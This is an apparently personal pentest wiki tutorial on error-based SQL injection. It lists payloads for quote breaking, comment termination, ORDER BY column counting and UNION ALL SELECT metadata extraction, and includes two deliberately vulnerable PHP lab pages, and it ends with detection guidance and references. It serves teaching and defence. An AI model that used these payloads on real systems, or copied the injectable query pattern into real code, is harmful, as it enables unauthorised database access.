# Error Based Basic Injection

## What is Error-Based SQL Injection?

Error-based SQL injection is a type of in-band SQL injection where attackers cause the database to generate error messages containing valuable information about the database structure, version, or configuration. These SQL errors are returned by the application and used by attackers to craft further attacks.

- It exploits insecure dynamic SQL queries where user input is directly concatenated into SQL statements without sanitation or prepared statements.

- The error messages returned reveal hints like database version, query structure, table names, or column names.

- This attack is one of the easiest and most direct techniques because it uses the same communication channel to inject and retrieve data.

## How Error-Based SQL Injection Works

1. **Finding Vulnerable Parameter:** Attacker inputs a single quote `'` or malformed value that intentionally breaks SQL syntax.
2. **Triggering SQL Error:** The broken query causes the database to throw an error.
3. **Extracting Information:** Error messages disclose sensitive info such as the type of database, version, or query details.
4. **Further Exploitation:** Using this information attacker crafts injections like UNION-based queries to dump data.

- Example error message from malformed input might be:

```text
You have an error in your SQL syntax; check the manual for the right syntax to use near '' at line 1
Warning: mysql_fetch_array() expects parameter 1 to be resource, boolean given...
```

- This reveals the database is MySQL, suitable injection payloads can then be tailored.


## Techniques for Error-Based SQL Injection

### 1. Using Single Quotes `'` to Test Injection

- Inject a single quote `1'` to cause syntax error. If error appears, the input is concatenated unsafely.

- Try logical payloads like: To test whether the condition bypasses filters.

```sql
?id=1' OR '1'='1
```


### 2. Using SQL Comments to Modify Queries

- `%23` or `#` represent comments to ignore the rest of the query.

- `--+` is another comment style to safely terminate injected queries.

> Example:

```sql
?id=1' --+
?id=1'%23
```

### 3. Detecting Number of Columns with `ORDER BY`

- To craft `UNION` injections, knowing the number of columns returned by the original query helps:

- Inject `ORDER BY` with incremental column numbers.

- Query executes normally until the column index is out of bounds, causing error.

- Last successful index = number of columns.

> Example payload sequence:

```sql
?id=1' ORDER BY 1--+
?id=1' ORDER BY 2--+
...
?id=1' ORDER BY N--+
```

### 4. Extracting Data Using `UNION ALL SELECT`

- Combine attacker-defined SELECT with original SELECT using `UNION ALL`.

- Number of columns and compatible datatypes must match original query.

- Injecting values like `1,2,3,...` helps identify which columns appear in output.

> Example:

```sql
?id=1' UNION ALL SELECT 1,2,3,4,5 --+
```

- If numbers appear, injection is successful.

### 5. Retrieve Database Metadata

- Common functions to obtain useful database info:

| Function | Purpose | Example Injection |
| :-- | :-- | :-- |
| `database()` | Current database name | `UNION SELECT 1,database(),3,...` |
| `current_user` | DB user executing query | `UNION SELECT 1,current_user,3,...` |
| `@@version` | MySQL version | `UNION SELECT 1,@@version,3,...` |

- These injections help attackers learn target environment and develop tailored attacks.

## Summary Table of Main Techniques

| Technique | Description | Example Injection |
| :-- | :-- | :-- |
| Single Quote Injection | Cause syntax error to reveal DB details | `id=1'` |
| SQL Comment Injection | Comment out remainder of query | `id=1' --+` or `id=1'%23` |
| Logical Operator Injection | Modify WHERE clause to always true | `id=1' OR '1'='1` |
| Detect Columns (ORDER BY) | Determine number of columns in query | `id=1' ORDER BY 3--+` |
| Union Select Injection | Extract data by unioning attacker query | `id=1' UNION ALL SELECT 1,2,3,4,5--+` |
| Metadata Extraction | Use SQL functions to get DB info | `union select 1,current_user,...` |

## error-based-string.php

```bash
vim error-based-string.php
```

```php
<?php

// Include the database connection script
include("connection.php");

?>

<!DOCTYPE html>
<html>
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Error Based String</title>
</head>
<body>

<div style=" margin-top:70px;font-size:23px; text-align:center">
  <h1><span class="style4"><font color="#8f1212ff"> Error based string</span><br></font></h1>

    <?php

    // Check if 'id' parameter is passed via GET request
    if (isset($_GET['id'])) {

        // Assign the 'id' parameter value from the GET request to a variable
        $id = $_GET['id'];

        // Construct an SQL query to select user record matching the given id
        $query = "SELECT * FROM users WHERE id='$id' LIMIT 0,1";

        //echo $query . "</br>";

        // Execute the query on the database connection
        $result = mysqli_query($connection, $query);

        // If the query fails, terminate with error message displaying MySQL error
        if (!$result) {
            die("Database Query Failed" . print_r(mysqli_error($connection)));
        }

        // If successful, fetch the resulting row as an associative array and display user info
        while ($row = mysqli_fetch_assoc($result)) {
            echo '<font color= "#0000ff">';
            echo 'Your ID:'. ' - ' . $row['id'];
            echo "<br>";
            echo 'Your User Name:' . ' - ' . $row['name'];
            echo "</font>";
        }
    }

    ?>

</body>
</html>
```



### Example URLs

- [http://192.0.2.31/web-pentest/error-based-string.php?id=1](http://192.0.2.31/web-pentest/error-based-string.php?id=1)
- [http://192.0.2.31/web-pentest/error-based-string.php?id=2](http://192.0.2.31/web-pentest/error-based-string.php?id=2)
- [http://192.0.2.31/web-pentest/error-based-string.php?id=3](http://192.0.2.31/web-pentest/error-based-string.php?id=3)

>These URLs execute queries fetching user data based on the `id` parameter. The page demonstrates error-based SQL injection since user input is directly concatenated into the query without sanitization.


### id Parameter Testing

| Input Example | Description |
| :-- | :-- |
| `id=1` | Should return a valid user if exists. |
| `id=-1` | Likely returns no result. |
| `id=9999999999999999999` | Tests large number handling. |
| `id=admin` | Causes SQL syntax error revealing DB info. |

> The string input (`admin`) breaks the query and triggers an error message, demonstrating error-based SQL injection vulnerability.


## Barrack the Query Using `'` (Single Quote)

- Testing injection with a single quote can confirm SQL vulnerability:

```text
http://192.0.2.31/web-pentest/error-based-string.php?id=1'
```

- If an SQL syntax error appears, it confirms unsanitized query insertion.

- Deeper testing payload:

```sql
?id=1' OR '1'='1
```

- Returns all records if vulnerable.


## Joining the Query

- Comment and logic operators allow query manipulation.

| Technique | Example | Explanation |
| :-- | :-- | :-- |
| URL encoded comment | `id=1'%23` or `id=1'#` | Ends query early. |
| Logical OR | `id=1' or '1` | Forces true condition. |
| Logical OR | `id=1' or 1='1` | Same objective, numeric variant. |
| SQL comment | `id=1' --+` | Comments trailing SQL. |
| Encoded comment | `id=1'%20--+` | Encoded space then comment. |

- These payloads illustrate how logic modification and commenting manipulate query outcomes.

## Finding the Number of Columns (ORDER BY)

- Incrementally test `ORDER BY` values to find table column count.

| Column Index | URL Example |
| :-- | :-- |
| 1 | `...id=1' order by 1%23` |
| 2 | `...id=1' order by 2%23` |
| 3 | `...id=1' order by 3%23` |
| 4 | `...id=1' order by 4%23` |
| 5 | `...id=1' order by 5%23` |
| 6 | `...id=1' order by 6%23` |
| 7 | `...id=1' order by 7%23` |
| 8 | `...id=1' order by 8%23` |

- Repeat using `--+` instead of `%23`. The last successful index (before an error) equals the total number of columns.

## Running Multiple SELECT Statements (UNION ALL)

- Combine multiple query results using `UNION ALL SELECT`:

| Example URL | Description |
| :-- | :-- |
| `id=1' union all select 1,2,3,4,5,6,7 --+` | Combines fake data with results. |
| `id=-1' union all select 1,2,3,4,5,6,7 --+` | Uses false record to inject. |
| `id=999999' union all select 1,2,3,4,5,6,7 --+` | Confirms injection success. |
| `id=admin' union all select 1,2,3,4,5,6,7 --+` | String-based confirmation. |

- If injection succeeds, columns display test numbers, revealing output columns for exploitation.

## Extract Database Information Using UNION ALL SELECT

| Target | Example URL | Function Used |
| :-- | :-- | :-- |
| Database name | `id=-1' union all select 1,database(),3,4,5,6,7 --+` | Reveals DB name |
| User name | `id=-1' union all select 1,current_user,3,4,5,6,7 --+` | Reveals DB user |
| Version info | `id=-1' union all select 1,@@version,3,4,5,6,7 --+` | Reveals DB version |

- Each payload replaces one column to display sensitive metadata from the backend server environment.


## error-based-string.php

```bash
vim error-based-string1.php
```

```php
<?php

// Include the database connection script
include("connection.php");

?>

<!DOCTYPE html>
<html>
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Error Based String</title>
</head>
<body>

<div style=" margin-top:70px;font-size:23px; text-align:center">
  <h1><span class="style4"><font color="#8f1212ff"> Error based string</span><br></font></h1>

    <?php

    // Check if 'id' parameter is passed via GET request
    if (isset($_GET['id'])) {

        // Assign the 'id' parameter value from the GET request to a variable
        $id = $_GET['id'];

        // Construct an SQL query to select user record matching the given id
        $query = 'SELECT * FROM users WHERE id="$id" LIMIT 0,1';

        //echo $query . "</br>";

        // Execute the query on the database connection
        $result = mysqli_query($connection, $query);

        // If the query fails, terminate with error message displaying MySQL error
        if (!$result) {
            die("Database Query Failed" . print_r(mysqli_error($connection)));
        }

        // If successful, fetch the resulting row as an associative array and display user info
        while ($row = mysqli_fetch_assoc($result)) {
            echo '<font color= "#0000ff">';
            echo 'Your ID:'. ' - ' . $row['id'];
            echo "<br>";
            echo 'Your User Name:' . ' - ' . $row['name'];
            echo "</font>";
        }
    }

    ?>

</body>
</html>
```

## Detection

Error-based injection is loud by construction: the technique *works* by making the database fail and reading the failure. Every stage of it — probing, column counting, extraction — produces database errors that you already generate and usually already log.

- **Database error rate on a single endpoint — the primary signal.** A parameterised query against a stable schema should produce essentially no runtime SQL errors. A cluster of them against one parameter is either a broken deploy or injection. Alert on the rate and the concentration, not on individual errors.

- **The `ORDER BY` column-count staircase.** `UNION`-based extraction must first match the column count, so it is preceded by `ORDER BY 1`, `ORDER BY 2`, `ORDER BY 3`… incrementing until the query fails. That ascending sequence from one source, terminating in an error, is a shape no application produces — and it appears in the error log even without full query logging. It is the earliest reliable warning you get, because it happens before any data leaves.

- **Unbalanced quotes and comment sequences in parameters.** The first probe is a single `'` to break the query. Requests where a parameter contains an odd number of quotes, or ends in `--`, `#` or `/*`, correlated with a `500` or a SQL error, are the initial fingerprinting.

- **`UNION SELECT` in the query log.** The application's own statements almost never contain one. Where query logging is available this is close to an exact-match rule, and it fires at the moment extraction begins.

- **Error text reaching the HTTP response.** Grep your own responses for `SQL syntax`, `mysql_fetch`, `SQLSTATE`, `ORA-`, `PG::`. Any hit is both a finding and the oracle this attack reads — a self-audit worth running continuously.

- **Catalogue access from the application's database user.** Extraction needs table and column names, so `information_schema` queries follow the column count — see [[Using-information_schema-for-SQL-Injection]].

> [!warning]
> **Do not "fix" this by hiding errors.** Suppressing error display removes the attacker's oracle *and* your detection, converting a loud attack into a blind one — see [[Boolean-based-Blind-SQL-Injection]] and [[Time-based-Blind-SQL-Injection]] for what it becomes. Show the user a generic message, log the full error server-side, and fix the actual defect with parameterised queries.

## References

- [PortSwigger Web Security Academy — SQL injection](https://portswigger.net/web-security/sql-injection)
- [OWASP — SQL Injection](https://owasp.org/www-community/attacks/SQL_Injection)
- [OWASP WSTG — 4.7.5 Testing for SQL Injection (WSTG-INPV-05)](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/05-Testing_for_SQL_Injection)
- [OWASP Cheat Sheet — SQL Injection Prevention](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html)
- [CWE-89 — Improper Neutralization of Special Elements used in an SQL Command](https://cwe.mitre.org/data/definitions/89.html)
- [OWASP Top 10:2021 — A03 Injection](https://owasp.org/Top10/A03_2021-Injection/)
- [OWASP WSTG — 4.8.1 Testing for Improper Error Handling](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/08-Testing_for_Error_Handling/01-Testing_For_Improper_Error_Handling)
- [PortSwigger Web Security Academy — Examining the database](https://portswigger.net/web-security/sql-injection/examining-the-database)
- [CWE-209 — Generation of Error Message Containing Sensitive Information](https://cwe.mitre.org/data/definitions/209.html)

---

## Related
- [[Database-Enumeration]] — next step: enumerate DB structure once injection works
- [[Payloads-for-error-based-SQL-injection-to-extract-information]] — ready-made error-based extraction payloads
- [[Blind-SQL-Injection]] — sibling SQLi technique when no errors are returned
- [[Web-Application-Penetration-Test]] — web testing hub
